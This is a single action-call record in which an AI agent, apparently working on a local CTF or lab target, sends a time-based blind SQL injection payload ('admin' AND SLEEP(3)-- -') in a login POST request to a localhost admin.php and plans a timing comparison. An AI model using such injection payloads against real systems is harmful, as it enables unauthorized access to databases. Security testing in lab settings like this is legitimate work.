# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送 SLEEP(3) 时间盲注 payload 量化延迟

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~4s，延迟≥3s 可重复则确认时间盲注，否则证伪转源码/其他攻击面","directly_call_identifier":"time_blind_sqli_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' AND SLEEP(3)-- -\u0026password=x123","redirect-times":3,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32867/admin.php"},"human_readable_thought":"发送 SLEEP(3) 时间盲注 payload 量化延迟","identifier":"time_blind_sqli_probe","next_movements":[{"content":"发送 admin' AND SLEEP(3)-- - 量化延迟，与 SLEEP(0) 对照确认时间盲注","id":"time_blind_sqli_probe","op":"add"}]}
```

